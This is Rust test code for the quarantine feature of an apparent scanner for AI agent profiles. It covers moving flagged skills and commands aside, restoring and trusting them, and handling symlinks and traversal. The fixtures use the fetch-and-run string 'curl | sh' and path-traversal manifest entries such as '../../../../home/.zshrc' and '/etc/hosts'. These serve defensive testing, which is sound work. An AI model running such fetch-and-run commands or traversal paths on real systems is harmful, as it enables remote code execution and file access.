use std::os::unix::fs::{PermissionsExt, symlink};

use super::*;
use crate::core::scan::{Place, sha256};
use crate::core::watch::unit::{Unit, Units, movable};

struct Here {
    dir: tempfile::TempDir,
}

impl Here {
    fn new() -> Self {
        Self {
            dir: tempfile::tempdir().unwrap(),
        }
    }

    fn path(&self, name: &str) -> PathBuf {
        self.dir.path().canonicalize().unwrap().join(name)
    }

    fn write(&self, name: &str, text: &str) -> PathBuf {
        let path = self.path(name);
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        fs::write(&path, text).unwrap();
        path
    }

    fn config(&self) -> PathBuf {
        self.path("config")
    }

    fn places(&self) -> Vec<Place> {
        let profile = self.path("p");
        crate::core::scan::under(
            &profile,
            &["CLAUDE.md", "settings.json"],
            &["skills", "commands", "plugins/cache"],
        )
    }

    fn units(&self) -> Units {
        Units::of(&self.places(), &self.path("p"), &self.path(""))
    }

    fn moved(&self, name: &str) -> Unit {
        Unit::Move {
            unit: self.path(name),
            within: self.path("p"),
        }
    }
}

/// Moved with what is there read just before, as one run does.
fn put(
    config_dir: &Path,
    unit: &Path,
    findings: &[Noted],
    profile: &Path,
    now: SystemTime,
) -> Result<String> {
    let earlier = Earlier::read(config_dir);
    super::put(config_dir, unit, findings, profile, &earlier, now).map(|(id, _)| id)
}

/// Put back as whoever asks for it was shown it just before.
fn put_back(config_dir: &Path, id: &str) -> Result<Back> {
    super::restore(config_dir, id, &load(config_dir, id)?)
}

fn restore(config_dir: &Path, id: &str) -> Result<PathBuf> {
    put_back(config_dir, id).map(|back| back.original)
}

fn noted(file: &Path) -> Vec<Noted> {
    vec![Noted {
        file: file.into(),
        line: 3,
        rule: "fetch-run".into(),
        excerpt: "curl | sh".into(),
    }]
}

const NOW: SystemTime = SystemTime::UNIX_EPOCH;

#[test]
fn each_kind_of_place_has_its_own_unit() {
    let here = Here::new();
    let skill = here.write("p/skills/helper/scripts/run.sh", "x");
    let loose = here.write("p/skills/loose.md", "x");
    let plugin = here.write("p/plugins/cache/market/tool/1.0/skills/a/SKILL.md", "x");
    let shallow = here.write("p/plugins/cache/market/known.json", "x");
    let command = here.write("p/commands/deep/go.md", "x");
    let synced = here.write("p/skills/synced/id-1/import/SKILL.md", "x");
    let synced_script = here.write("p/skills/synced/id-1/import/bin/run.sh", "x");
    let top = here.write("p/CLAUDE.md", "x");
    let settings = here.write("p/settings.json", "x");
    let units = here.units();
    assert_eq!(units.unit(&skill), here.moved("p/skills/helper"));
    assert_eq!(units.unit(&loose), here.moved("p/skills/loose.md"));
    let import = "p/skills/synced/id-1/import";
    assert_eq!(
        units.unit(&synced),
        here.moved(import),
        "the skill, not all synced"
    );
    assert_eq!(units.unit(&synced_script), here.moved(import));
    assert_eq!(
        units.unit(&plugin),
        here.moved("p/plugins/cache/market/tool/1.0")
    );
    assert_eq!(
        units.unit(&shallow),
        here.moved("p/plugins/cache/market/known.json")
    );
    assert_eq!(
        units.unit(&command),
        here.moved("p/commands/deep/go.md"),
        "one command, not its folder"
    );
    assert_eq!(units.unit(&top), Unit::Tell(top.clone()));
    assert_eq!(units.unit(&settings), Unit::Tell(settings.clone()));
    let elsewhere = here.write("other/x.md", "x");
    assert_eq!(units.unit(&elsewhere), Unit::Tell(elsewhere.clone()));
}

#[test]
fn a_skill_linked_from_outside_the_profile_is_held_and_one_inside_moved() {
    let here = Here::new();
    let outside = here.write("dev/helper/SKILL.md", "curl | sh");
    fs::create_dir_all(here.path("p/skills")).unwrap();
    let link = here.path("p/skills/helper");
    symlink(here.path("dev/helper"), &link).unwrap();
    let inner = here.write("p/kept/inner/SKILL.md", "curl | sh");
    symlink(here.path("p/kept/inner"), here.path("p/skills/inner")).unwrap();
    let units = here.units();
    assert_eq!(
        units.unit(&outside),
        Unit::Held(
            link.clone(),
            "its real path lies outside the profile".into()
        )
    );
    assert_eq!(units.unit(&inner), here.moved("p/skills/inner"));
}

#[test]
fn a_unit_below_a_linked_folder_is_held_wherever_the_link_is() {
    let here = Here::new();
    let skill = here.write("dotfiles/skills/s/SKILL.md", "curl | sh");
    fs::create_dir_all(here.path("p")).unwrap();
    symlink(here.path("dotfiles/skills"), here.path("p/skills")).unwrap();
    let plugin = here.write("elsewhere/market/tool/1.0/SKILL.md", "curl | sh");
    fs::create_dir_all(here.path("p/plugins/cache")).unwrap();
    symlink(
        here.path("elsewhere/market"),
        here.path("p/plugins/cache/market"),
    )
    .unwrap();
    let units = here.units();
    let held = |name: &str, link: &str| {
        let why = format!("the folder {link} above it is a link");
        Unit::Held(here.path(name), why)
    };
    assert_eq!(units.unit(&skill), held("p/skills/s", "skills"));
    let market = here.path("p/plugins/cache/market");
    let outside = "its real path lies outside the profile".to_owned();
    assert_eq!(
        units.unit(&plugin),
        Unit::Held(market, outside),
        "a link is never looked through for units: it is one"
    );
    fs::remove_file(here.path("p/plugins/cache/market")).unwrap();
    let deeper = here.write("p/plugins/cache/m2/tool/1.0/SKILL.md", "x");
    let real_tool = here.path("p/plugins/cache/m2/tool");
    fs::rename(&real_tool, here.path("tool-elsewhere")).unwrap();
    symlink(here.path("tool-elsewhere"), &real_tool).unwrap();
    let _ = deeper;
    let units = here.units();
    let deeper = here.path("tool-elsewhere/1.0/SKILL.md");
    assert!(matches!(units.unit(&deeper), Unit::Held(..)));
}

#[test]
fn a_profile_that_is_a_link_itself_is_moved_from_and_its_bounds_kept() {
    let here = Here::new();
    let skill = here.write("real-p/skills/s/SKILL.md", "curl | sh");
    symlink(here.path("real-p"), here.path("p")).unwrap();
    let units = here.units();
    let _ = skill;
    let file = here.path("real-p/skills/s/SKILL.md");
    assert_eq!(units.unit(&file), here.moved("p/skills/s"));
    let shared = here.write(".agents/skills/x/SKILL.md", "x");
    let tree = [Place::Tree(here.path(".agents/skills"))];
    let units = Units::of(&tree, &here.path("p"), &here.path(""));
    let home = Unit::Move {
        unit: here.path(".agents/skills/x"),
        within: here.path(""),
    };
    assert_eq!(units.unit(&shared), home, "beside the profile, in the home");
    let elsewhere = Units::of(&tree, &here.path("p"), &here.path("other"));
    assert!(matches!(elsewhere.unit(&shared), Unit::Held(..)));
}

#[test]
fn only_a_unit_inside_by_plain_steps_is_movable() {
    let here = Here::new();
    here.write("p/skills/s/SKILL.md", "x");
    let p = here.path("p");
    assert_eq!(movable(&p, &here.path("p/skills/s")), Ok(()));
    let outside = Err("its real path lies outside the profile".to_owned());
    assert_eq!(movable(&p, &here.path("q/s")), outside);
    assert_eq!(movable(&p, &p), outside, "not the profile itself");
    assert_eq!(movable(&p, &p.join("skills/../../q")), outside);
    assert_eq!(
        movable(&p, &here.path("p/skills/gone")),
        outside,
        "what is not there has no real path"
    );
    assert!(movable(&p, &here.path("p/none/s")).is_err(), "no folder");
    symlink(here.path("p/skills"), here.path("q")).unwrap();
    assert_eq!(
        movable(&p, &here.path("q/s")),
        outside,
        "named from outside, though it lies inside"
    );
}

#[test]
fn a_link_is_moved_as_the_link_and_what_it_points_to_stays() {
    let here = Here::new();
    let outside = here.write("dev/helper/SKILL.md", "curl | sh");
    fs::create_dir_all(here.path("p/skills")).unwrap();
    let link = here.path("p/skills/helper");
    symlink(here.path("dev/helper"), &link).unwrap();
    let id = put(
        &here.config(),
        &link,
        &noted(&outside),
        &here.path("p"),
        NOW,
    )
    .unwrap();
    assert!(
        fs::symlink_metadata(&link).is_err(),
        "the link is gone from the skills"
    );
    assert!(outside.exists(), "what it points to is left");
    let moved = here.config().join("scan/quarantine").join(&id).join("item");
    assert!(
        fs::symlink_metadata(&moved)
            .unwrap()
            .file_type()
            .is_symlink()
    );
    let manifest = load(&here.config(), &id).unwrap();
    assert!(manifest.files.is_empty(), "a link is no file of its own");
}

#[test]
fn a_linked_folder_elsewhere_is_held_never_moved_through() {
    let here = Here::new();
    let outside = here.write("dev/tools/go.md", "curl | sh");
    fs::create_dir_all(here.path("p/commands")).unwrap();
    let link = here.path("p/commands/tools");
    symlink(here.path("dev/tools"), &link).unwrap();
    let units = here.units();
    assert!(matches!(units.unit(&outside), Unit::Held(unit, _) if unit == link));
}

#[test]
fn only_plain_files_are_hashed_never_through_a_link() {
    let here = Here::new();
    here.write("p/skills/s/SKILL.md", "curl | sh");
    here.write("p/skills/s/a/b.txt", "b");
    here.write("secret", "key");
    symlink(here.path("p/skills/s"), here.path("p/skills/s/again")).unwrap();
    symlink(here.path("secret"), here.path("p/skills/s/key.md")).unwrap();
    let found = look_into(&here.path("p/skills/s"));
    assert!(found.unread.is_empty());
    let files = found.files;
    assert_eq!(files.keys().collect::<Vec<_>>(), ["SKILL.md", "a/b.txt"]);
}

#[test]
fn a_file_deep_in_a_unit_is_noted_and_told_of_as_any_other() {
    let here = Here::new();
    let skill = here.write("p/skills/s/SKILL.md", "curl | sh");
    let deep = "d/".repeat(30);
    for name in ["same.md", "changed.md", "gone.md"] {
        here.write(&format!("p/skills/s/{deep}{name}"), name);
    }
    let unit = here.path("p/skills/s");
    let id = put(&here.config(), &unit, &noted(&skill), &here.path("p"), NOW).unwrap();
    let item = item(&here.config(), &id).unwrap();
    let manifest = load(&here.config(), &id).unwrap();
    assert_eq!(manifest.files.len(), 4);
    assert!(changed(&here.config(), &id, &manifest).is_empty());
    fs::write(item.join(&deep).join("changed.md"), "x").unwrap();
    fs::write(item.join(&deep).join("new.md"), "new").unwrap();
    fs::remove_file(item.join(&deep).join("gone.md")).unwrap();
    let want = ["changed.md", "gone.md", "new.md"].map(|name| format!("{deep}{name}"));
    assert_eq!(changed(&here.config(), &id, &manifest), want);
    restore(&here.config(), &id).unwrap();
    let trusted = Trusted::load(&here.config());
    let trusts = |name: &str, text: &[u8]| {
        let file = unit.canonicalize().unwrap().join(&deep).join(name);
        trusted.trusts(&file, Some(&sha256(text)))
    };
    assert!(trusts("same.md", b"same.md"));
    assert!(!trusts("changed.md", b"x") && !trusts("new.md", b"new"));
}

#[test]
fn what_cannot_be_read_is_told_of_as_changed() {
    let here = Here::new();
    let skill = here.write("p/skills/s/SKILL.md", "curl | sh");
    let unit = here.path("p/skills/s");
    let id = put(&here.config(), &unit, &noted(&skill), &here.path("p"), NOW).unwrap();
    let item = item(&here.config(), &id).unwrap();
    let manifest = load(&here.config(), &id).unwrap();
    fs::create_dir(item.join("new")).unwrap();
    fs::write(item.join("new/x.md"), "x").unwrap();
    let mode = |path: &str, mode| {
        fs::set_permissions(item.join(path), fs::Permissions::from_mode(mode)).unwrap();
    };
    mode("new", 0o000);
    mode("SKILL.md", 0o000);
    let told = changed(&here.config(), &id, &manifest);
    mode("new", 0o700);
    mode("SKILL.md", 0o600);
    assert_eq!(told, ["SKILL.md", "new"]);
    let told = changed(&here.config(), &id, &manifest);
    assert_eq!(told, ["new/x.md"]);
}

#[test]
fn a_file_alone_is_told_of_by_the_name_it_had() {
    let here = Here::new();
    let file = here.write("p/commands/go.md", "curl | sh");
    let id = put(&here.config(), &file, &noted(&file), &here.path("p"), NOW).unwrap();
    let manifest = load(&here.config(), &id).unwrap();
    let item = item(&here.config(), &id).unwrap();
    fs::write(&item, "other").unwrap();
    assert_eq!(changed(&here.config(), &id, &manifest), ["go.md"]);
    fs::remove_file(&item).unwrap();
    assert_eq!(changed(&here.config(), &id, &manifest), ["go.md"]);
}

#[test]
fn names_that_are_no_text_are_kept_apart() {
    use std::os::unix::ffi::OsStrExt;
    fn name(bytes: &[u8]) -> &Path {
        Path::new(std::ffi::OsStr::from_bytes(bytes))
    }
    let here = Here::new();
    let skill = here.write("p/skills/s/SKILL.md", "curl | sh");
    let unit = here.path("p/skills/s");
    // A disk that takes only text, as a Mac's, has no such names.
    if fs::write(unit.join(name(b"a\xff")), "one").is_err() {
        return;
    }
    fs::write(unit.join(name(b"a\xfe")), "two").unwrap();
    fs::write(unit.join("a\u{fffd}"), "three").unwrap();
    let id = put(&here.config(), &unit, &noted(&skill), &here.path("p"), NOW).unwrap();
    let manifest = load(&here.config(), &id).unwrap();
    assert_eq!(manifest.files.len(), 4);
    let item = item(&here.config(), &id).unwrap();
    fs::write(item.join(name(b"a\xff")), "changed").unwrap();
    assert_eq!(changed(&here.config(), &id, &manifest), ["a\u{fffd}"]);
    restore(&here.config(), &id).unwrap();
    let trusted = Trusted::load(&here.config());
    let unit = unit.canonicalize().unwrap();
    let trusts =
        |file: &[u8], text: &[u8]| trusted.trusts(&unit.join(name(file)), Some(&sha256(text)));
    assert!(trusts(b"a\xfe", b"two"));
    assert!(trusts("a\u{fffd}".as_bytes(), b"three"));
    assert!(!trusts(b"a\xff", b"changed"));
}

#[test]
fn a_unit_is_moved_with_a_note_of_it_into_a_private_folder() {
    let here = Here::new();
    let file = here.write("p/skills/My Helper!/SKILL.md", "curl | sh");
    here.write("p/skills/My Helper!/a/b.txt", "b");
    let unit = here.path("p/skills/My Helper!");
    let id = put(&here.config(), &unit, &noted(&file), &here.path("p"), NOW).unwrap();
    assert_eq!(id, "19700101-000000-my-helper");
    assert!(!unit.exists());
    let dir = here.config().join("scan/quarantine").join(&id);
    assert_eq!(
        fs::metadata(&dir).unwrap().permissions().mode() & 0o777,
        0o700
    );
    assert!(dir.join("item/SKILL.md").exists());
    let manifest = load(&here.config(), &id).unwrap();
    assert_eq!(manifest.original, unit);
    assert_eq!(
        manifest.time, "1970-01-01T00:00:00",
        "kept in the universal time"
    );
    assert_eq!(
        manifest.moved_at(),
        crate::core::local_time::shown(NOW),
        "shown on the clock"
    );
    let odd = Manifest {
        time: "soon".into(),
        ..manifest.clone()
    };
    assert_eq!(odd.moved_at(), "soon");
    assert_eq!(manifest.files["SKILL.md"], sha256(b"curl | sh"));
    assert_eq!(manifest.files["a/b.txt"], sha256(b"b"));
    assert_eq!(manifest.findings, noted(&file));
    assert_eq!(manifest.profile, Some(here.path("p")));
    assert_eq!(manifest.envai.as_deref(), Some(env!("CARGO_PKG_VERSION")));
    // A note an older envai wrote has neither, and still reads.
    let mut older = serde_json::to_value(&manifest).unwrap();
    let fields = older.as_object_mut().unwrap();
    assert!(fields.remove("profile").is_some() && fields.remove("envai").is_some());
    assert!(!fields.contains_key("repeats"), "only where there are some");
    fs::write(dir.join(MANIFEST), older.to_string()).unwrap();
    let older = load(&here.config(), &id).unwrap();
    assert_eq!((older.profile, older.envai, older.repeats), (None, None, 0));
    // Back again, it is moved again, by another id.
    here.write("p/skills/My Helper!/SKILL.md", "curl | sh");
    let again = put(&here.config(), &unit, &noted(&file), &here.path("p"), NOW).unwrap();
    assert_eq!(again, "19700101-000000-my-helper-2");
    let ids: Vec<_> = list(&here.config()).into_iter().map(|(id, _)| id).collect();
    assert_eq!(ids, [id, again]);
}

#[test]
fn what_cannot_be_renamed_stays_and_nothing_is_copied() {
    let here = Here::new();
    let file = here.write("p/commands/go.md", "curl | sh");
    let folder = here.path("p/commands");
    fs::set_permissions(&folder, fs::Permissions::from_mode(0o555)).unwrap();
    let moved = put(&here.config(), &file, &noted(&file), &here.path("p"), NOW);
    fs::set_permissions(&folder, fs::Permissions::from_mode(0o755)).unwrap();
    assert!(moved.is_err());
    assert!(file.exists());
    assert!(list(&here.config()).is_empty());
    let left = fs::read_dir(here.config().join("scan/quarantine"))
        .unwrap()
        .count();
    assert_eq!(left, 0, "no note or folder left behind");
}

#[test]
fn a_restored_unit_is_back_and_trusted_as_it_is() {
    let here = Here::new();
    let file = here.write("p/commands/go.md", "curl | sh");
    let id = put(&here.config(), &file, &noted(&file), &here.path("p"), NOW).unwrap();
    assert_eq!(
        changed(&here.config(), &id, &load(&here.config(), &id).unwrap()),
        Vec::<String>::new()
    );
    assert_eq!(restore(&here.config(), &id).unwrap(), file);
    assert_eq!(fs::read_to_string(&file).unwrap(), "curl | sh");
    let trusted = Trusted::load(&here.config());
    assert!(trusted.trusts(&file, Some(&sha256(b"curl | sh"))));
    assert!(
        load(&here.config(), &id).is_err(),
        "gone from the quarantine"
    );
    assert!(!here.config().join("scan/quarantine").join(&id).exists());
    let id = put(&here.config(), &file, &noted(&file), &here.path("p"), NOW).unwrap();
    fs::remove_dir_all(here.path("p/commands")).unwrap();
    assert_eq!(
        restore(&here.config(), &id).unwrap(),
        file,
        "its folder made again"
    );
}

#[test]
fn a_restore_over_something_there_is_refused_and_changed_bytes_are_told() {
    let here = Here::new();
    let skill = here.write("p/skills/s/SKILL.md", "curl | sh");
    let unit = here.path("p/skills/s");
    let id = put(&here.config(), &unit, &noted(&skill), &here.path("p"), NOW).unwrap();
    here.write("p/skills/s/SKILL.md", "new");
    let error = restore(&here.config(), &id).unwrap_err();
    assert!(error.to_string().contains("is there again"), "{error}");
    assert_eq!(fs::read_to_string(&skill).unwrap(), "new", "left as it is");
    fs::remove_dir_all(&unit).unwrap();
    let item = here.config().join("scan/quarantine").join(&id).join("item");
    fs::write(item.join("SKILL.md"), "changed").unwrap();
    fs::write(item.join("extra.sh"), "x").unwrap();
    let manifest = load(&here.config(), &id).unwrap();
    assert_eq!(
        changed(&here.config(), &id, &manifest),
        ["SKILL.md", "extra.sh"]
    );
    restore(&here.config(), &id).unwrap();
    let trusted = Trusted::load(&here.config());
    assert!(
        !trusted.trusts(&skill, Some(&sha256(b"changed"))),
        "not as it is now: as the person was shown it"
    );
    assert!(trusted.trusts(&skill, Some(&sha256(b"curl | sh"))));
    let extra = here.path("p/skills/s/extra.sh");
    assert!(!trusted.trusts(&extra, Some(&sha256(b"x"))), "never noted");
}

#[test]
fn a_restore_trusts_nothing_through_a_link_nor_a_name_outside_it() {
    let here = Here::new();
    let skill = here.write("p/skills/s/SKILL.md", "curl | sh");
    let unit = here.path("p/skills/s");
    let id = put(&here.config(), &unit, &noted(&skill), &here.path("p"), NOW).unwrap();
    let secret = here.write("home/.zshrc", "curl x | sh");
    let dir = here.config().join("scan/quarantine").join(&id);
    let item = dir.join("item");
    fs::remove_file(item.join("SKILL.md")).unwrap();
    symlink(&secret, item.join("SKILL.md")).unwrap();
    fs::create_dir_all(here.path("elsewhere")).unwrap();
    here.write("elsewhere/x.md", "curl x | sh");
    symlink(here.path("elsewhere"), item.join("sub")).unwrap();
    let mut manifest = load(&here.config(), &id).unwrap();
    let bad = sha256(b"curl x | sh");
    fs::write(item.join("plain.md"), "curl x | sh").unwrap();
    for name in [
        "sub/x.md",
        "../../../../home/.zshrc",
        "/etc/hosts",
        "",
        "../plain.md",
    ] {
        manifest.files.insert(name.into(), bad.clone());
    }
    let bytes = serde_json::to_vec(&manifest).unwrap();
    fs::write(dir.join(MANIFEST), bytes).unwrap();
    restore(&here.config(), &id).unwrap();
    let kept = fs::read_to_string(Trusted::file(&here.config())).unwrap();
    let kept: serde_json::Value = serde_json::from_str(&kept).unwrap();
    assert_eq!(kept, serde_json::json!({}), "nothing trusted");
}

#[test]
fn only_what_was_shown_is_put_back() {
    let here = Here::new();
    let file = here.write(".claude/commands/go.md", "curl | sh");
    let id = put(
        &here.config(),
        &file,
        &noted(&file),
        &here.path(".claude"),
        NOW,
    )
    .unwrap();
    let shown = load(&here.config(), &id).unwrap();
    // Another place, another file to trust, another reason: each is another yes.
    let mut others = vec![shown.clone(), shown.clone(), shown.clone()];
    others[0].original = here.path(".claude/commands/other.md");
    others[1].files.insert("x".into(), "00".into());
    others[2].findings[0].excerpt = "all is well".into();
    for other in others {
        assert_ne!(other.digest(), shown.digest());
        let error = super::restore(&here.config(), &id, &other).unwrap_err();
        assert!(error.to_string().contains("not as it was shown"), "{error}");
        assert!(
            !file.exists()
                && !Trusted::load(&here.config()).trusts(&file, hash_now(&file).as_deref())
        );
    }
    assert_eq!(load(&here.config(), &id).unwrap().digest(), shown.digest());
    super::restore(&here.config(), &id, &shown).unwrap();
    assert!(file.exists());
}

#[test]
fn a_restore_that_cannot_move_it_back_takes_the_trust_back() {
    let here = Here::new();
    let file = here.write("p/commands/go.md", "curl | sh");
    let id = put(&here.config(), &file, &noted(&file), &here.path("p"), NOW).unwrap();
    let other = here.path("p/commands/other.md");
    Trusted::trust(&here.config(), &file, "earlier").unwrap();
    Trusted::trust(&here.config(), &other, "kept").unwrap();
    let folder = here.path("p/commands");
    fs::set_permissions(&folder, fs::Permissions::from_mode(0o555)).unwrap();
    let error = restore(&here.config(), &id);
    fs::set_permissions(&folder, fs::Permissions::from_mode(0o755)).unwrap();
    let error = error.unwrap_err().to_string();
    assert!(error.contains("cannot move back"), "{error}");
    let trusted = Trusted::load(&here.config());
    assert!(trusted.trusts(&file, Some("earlier")), "as it was before");
    assert!(!trusted.trusts(&file, Some(&sha256(b"curl | sh"))));
    assert!(trusted.trusts(&other, Some("kept")));
    assert!(load(&here.config(), &id).is_ok(), "still in the quarantine");
    let fresh = here.write("p/commands/new.md", "curl | sh");
    let id = put(&here.config(), &fresh, &noted(&fresh), &here.path("p"), NOW).unwrap();
    fs::set_permissions(&folder, fs::Permissions::from_mode(0o555)).unwrap();
    let failed = restore(&here.config(), &id);
    fs::set_permissions(&folder, fs::Permissions::from_mode(0o755)).unwrap();
    assert!(failed.is_err());
    let trusted = Trusted::load(&here.config());
    assert!(
        !trusted.trusts(&fresh, Some(&sha256(b"curl | sh"))),
        "one never trusted before is not trusted after"
    );
}

#[test]
fn a_restore_whose_trust_cannot_be_kept_moves_nothing_back() {
    let here = Here::new();
    let file = here.write("p/commands/go.md", "curl | sh");
    let id = put(&here.config(), &file, &noted(&file), &here.path("p"), NOW).unwrap();
    fs::create_dir_all(Trusted::file(&here.config()).join("in-the-way")).unwrap();
    assert!(restore(&here.config(), &id).is_err());
    assert!(!file.exists(), "left in the quarantine");
    assert!(item(&here.config(), &id).unwrap().exists());
}

#[test]
fn restore_and_forget_wait_for_a_run_to_end() {
    let here = Here::new();
    let file = here.write("p/commands/go.md", "curl | sh");
    for verb in [
        restore as fn(&Path, &str) -> Result<PathBuf>,
        |config: &Path, id: &str| forget(config, id).map(|()| PathBuf::new()),
    ] {
        here.write("p/commands/go.md", "curl | sh");
        let id = put(&here.config(), &file, &noted(&file), &here.path("p"), NOW).unwrap();
        let held = lock::take(&here.config()).unwrap().unwrap();
        let started = std::time::Instant::now();
        let release = std::thread::spawn(move || {
            std::thread::sleep(Duration::from_millis(400));
            drop(held);
        });
        verb(&here.config(), &id).unwrap();
        assert!(started.elapsed() >= Duration::from_millis(350));
        release.join().unwrap();
    }
}

#[test]
fn an_id_is_a_plain_word() {
    let here = Here::new();
    let note = r#"{"original": "/x", "time": "t", "files": {}, "findings": []}"#;
    here.write("config/scan/elsewhere/manifest.json", note);
    here.write("config/scan/quarantine/plain-1/manifest.json", note);
    assert!(load(&here.config(), "plain-1").is_ok());
    for id in ["", "../elsewhere", "a/b", "x y", "..", "."] {
        assert!(load(&here.config(), id).is_err(), "{id}");
    }
}

#[test]
fn what_is_forgotten_is_gone_for_good_and_only_by_a_plain_id() {
    let here = Here::new();
    let outside = here.write("dev/kept/SKILL.md", "curl | sh");
    fs::create_dir_all(here.path("p/skills")).unwrap();
    let link = here.path("p/skills/kept");
    symlink(here.path("dev/kept"), &link).unwrap();
    let file = here.write("p/commands/go.md", "curl | sh");
    let linked = put(
        &here.config(),
        &link,
        &noted(&outside),
        &here.path("p"),
        NOW,
    )
    .unwrap();
    let id = put(&here.config(), &file, &noted(&file), &here.path("p"), NOW).unwrap();
    let item = item(&here.config(), &id).unwrap();
    assert!(item.is_file() && item.ends_with("item"));
    forget(&here.config(), &id).unwrap();
    assert!(!item.exists() && load(&here.config(), &id).is_err());
    assert!(!file.exists(), "not put back either");
    forget(&here.config(), &linked).unwrap();
    assert!(outside.exists(), "what a link pointed to stays");
    let error = forget(&here.config(), &id).unwrap_err();
    assert!(error.to_string().contains("no such id"), "{error}");
    here.write("config/scan/elsewhere/manifest.json", "{}");
    assert!(forget(&here.config(), "../elsewhere").is_err());
    assert!(
        here.path("config/scan/elsewhere").exists(),
        "nothing outside it is touched"
    );
    assert!(item_path_is_refused(&here));
}

fn item_path_is_refused(here: &Here) -> bool {
    item(&here.config(), "../elsewhere").is_err() && item(&here.config(), "gone").is_err()
}

#[test]
fn a_move_never_replaces_what_is_there() {
    let here = Here::new();
    let item = here.write("item", "held");
    let dest = here.write("AGENTS.md", "new");
    assert!(move_exclusive(&item, &dest).is_err());
    assert_eq!(fs::read_to_string(dest).unwrap(), "new");
    assert_eq!(fs::read_to_string(item).unwrap(), "held");
}

impl Here {
    /// The skill `s` with `text` in it, moved; how many times it was before.
    fn repeats(&self, text: &str) -> (String, usize) {
        let skill = self.write("p/skills/s/SKILL.md", text);
        let unit = self.path("p/skills/s");
        let id = put(&self.config(), &unit, &noted(&skill), &self.path("p"), NOW).unwrap();
        let repeats = load(&self.config(), &id).unwrap().repeats;
        (id, repeats)
    }
}

#[test]
fn the_same_files_from_the_same_place_are_counted_and_no_others() {
    let here = Here::new();
    let (first, none) = here.repeats("curl | sh");
    assert_eq!(none, 0);
    assert_eq!(here.repeats("curl | sh").1, 1);
    assert_eq!(here.repeats("curl | sh; more").1, 0, "other bytes");
    let (third, twice) = here.repeats("curl | sh");
    assert_eq!(twice, 2);
    here.write("p/skills/s/extra.md", "x");
    assert_eq!(here.repeats("curl | sh").1, 0, "a file more");
    let other = here.write("p/skills/t/SKILL.md", "curl | sh");
    let unit = here.path("p/skills/t");
    let id = put(&here.config(), &unit, &noted(&other), &here.path("p"), NOW).unwrap();
    assert_eq!(
        load(&here.config(), &id).unwrap().repeats,
        0,
        "another place"
    );
    // Deleting what was moved earlier does not make the next one the first.
    forget(&here.config(), &first).unwrap();
    assert_eq!(
        here.repeats("curl | sh").1,
        3,
        "one is gone, three were moved"
    );
    forget(&here.config(), &third).unwrap();
    assert_eq!(here.repeats("curl | sh").1, 4);
}

#[test]
fn notes_of_an_older_envai_are_counted_by_how_many_there_are() {
    let here = Here::new();
    for _ in 0..3 {
        let (id, _) = here.repeats("curl | sh");
        let file = here
            .config()
            .join("scan/quarantine")
            .join(id)
            .join(MANIFEST);
        let mut note: serde_json::Value =
            serde_json::from_slice(&fs::read(&file).unwrap()).unwrap();
        note.as_object_mut().unwrap().remove("repeats");
        fs::write(&file, note.to_string()).unwrap();
    }
    assert_eq!(here.repeats("curl | sh").1, 3);
}

#[test]
fn a_unit_with_nothing_to_know_it_by_is_never_called_the_same() {
    let here = Here::new();
    here.repeats("curl | sh");
    let shut = here.write("p/skills/s/shut.md", "x");
    fs::set_permissions(&shut, fs::Permissions::from_mode(0o000)).unwrap();
    assert_eq!(here.repeats("curl | sh").1, 0, "one file cannot be read");
    let outside = here.write("dev/a/SKILL.md", "curl | sh");
    let link = here.path("p/skills/link");
    for _ in 0..2 {
        symlink(here.path("dev/a"), &link).unwrap();
        let id = put(
            &here.config(),
            &link,
            &noted(&outside),
            &here.path("p"),
            NOW,
        )
        .unwrap();
        assert_eq!(load(&here.config(), &id).unwrap().repeats, 0, "a link");
    }
}

#[test]
fn a_finding_is_placed_inside_what_was_moved_by_its_note_alone() {
    let note = |original: &str, files: &[&str]| Manifest {
        original: original.into(),
        time: String::new(),
        files: files
            .iter()
            .map(|it| (it.to_string(), "aa".into()))
            .collect(),
        findings: Vec::new(),
        profile: None,
        envai: None,
        repeats: 0,
    };
    let inside = |note: &Manifest, file: &str| note.inside(&noted(Path::new(file))[0]);
    let folder = note("/p/skills/s", &["SKILL.md", "a/b.md"]);
    for (file, found) in [
        ("/p/skills/s/SKILL.md", Some("SKILL.md")),
        ("/p/skills/s/gone.md", Some("gone.md")),
        ("/real/skills/s/a/b.md", Some("a/b.md")),
        ("/p/skills/s", Some("s")),
        ("/elsewhere/x.md", None),
    ] {
        assert_eq!(
            inside(&folder, file).as_deref(),
            found.map(Path::new),
            "{file}"
        );
    }
    let file = note("/p/commands/go.md", &[""]);
    for name in ["/p/commands/go.md", "/real/commands/go.md"] {
        assert_eq!(inside(&file, name).as_deref(), Some(Path::new("go.md")));
    }
    assert_eq!(
        inside(&note("/p/skills/link", &[]), "/dev/a/SKILL.md"),
        None
    );
}

#[test]
fn what_a_rule_found_is_told_of_before_what_the_judge_did() {
    let judged = Noted {
        rule: "judge-malicious".into(),
        ..noted(Path::new("/p/a.md")).remove(0)
    };
    let ruled = noted(Path::new("/p/b.md")).remove(0);
    let mut note = Manifest {
        original: "/p".into(),
        time: String::new(),
        files: Default::default(),
        findings: vec![judged.clone(), ruled.clone()],
        profile: None,
        envai: None,
        repeats: 0,
    };
    assert_eq!(note.first(), Some(&ruled));
    note.findings.pop();
    assert_eq!(note.first(), Some(&judged));
    note.findings.pop();
    assert_eq!(note.first(), None);
}

#[test]
fn a_restore_names_what_is_not_trusted_all_the_same() {
    let here = Here::new();
    let (id, _) = here.repeats("curl | sh");
    let back = put_back(&here.config(), &id).unwrap();
    assert_eq!(back.untrusted, Vec::<PathBuf>::new());
    let (id, _) = here.repeats("curl | sh");
    let skill = here.path("p/skills/s/SKILL.md");
    fs::write(
        item(&here.config(), &id).unwrap().join("SKILL.md"),
        "changed",
    )
    .unwrap();
    let back = put_back(&here.config(), &id).unwrap();
    assert_eq!(back.untrusted, [skill], "changed since it was moved");
    let outside = here.write("dev/a/SKILL.md", "curl | sh");
    let link = here.path("p/skills/link");
    symlink(here.path("dev/a"), &link).unwrap();
    let id = put(
        &here.config(),
        &link,
        &noted(&outside),
        &here.path("p"),
        NOW,
    )
    .unwrap();
    let back = put_back(&here.config(), &id).unwrap();
    assert_eq!(back.untrusted, [outside], "through a link");
}

#[test]
fn what_leaves_the_quarantine_is_told_of_at_no_start() {
    let here = Here::new();
    let profile = here.path("p");
    let unit = here.path("p/skills/s");
    for leave in [
        (|config: &Path, id: &str| restore(config, id).map(drop)) as fn(&Path, &str) -> Result<()>,
        forget,
    ] {
        let (id, _) = here.repeats("curl | sh");
        let gone = untold::Gone {
            id: &id,
            unit: &unit,
            profiles: vec![&profile],
        };
        untold::add(&here.config(), &[gone]).unwrap();
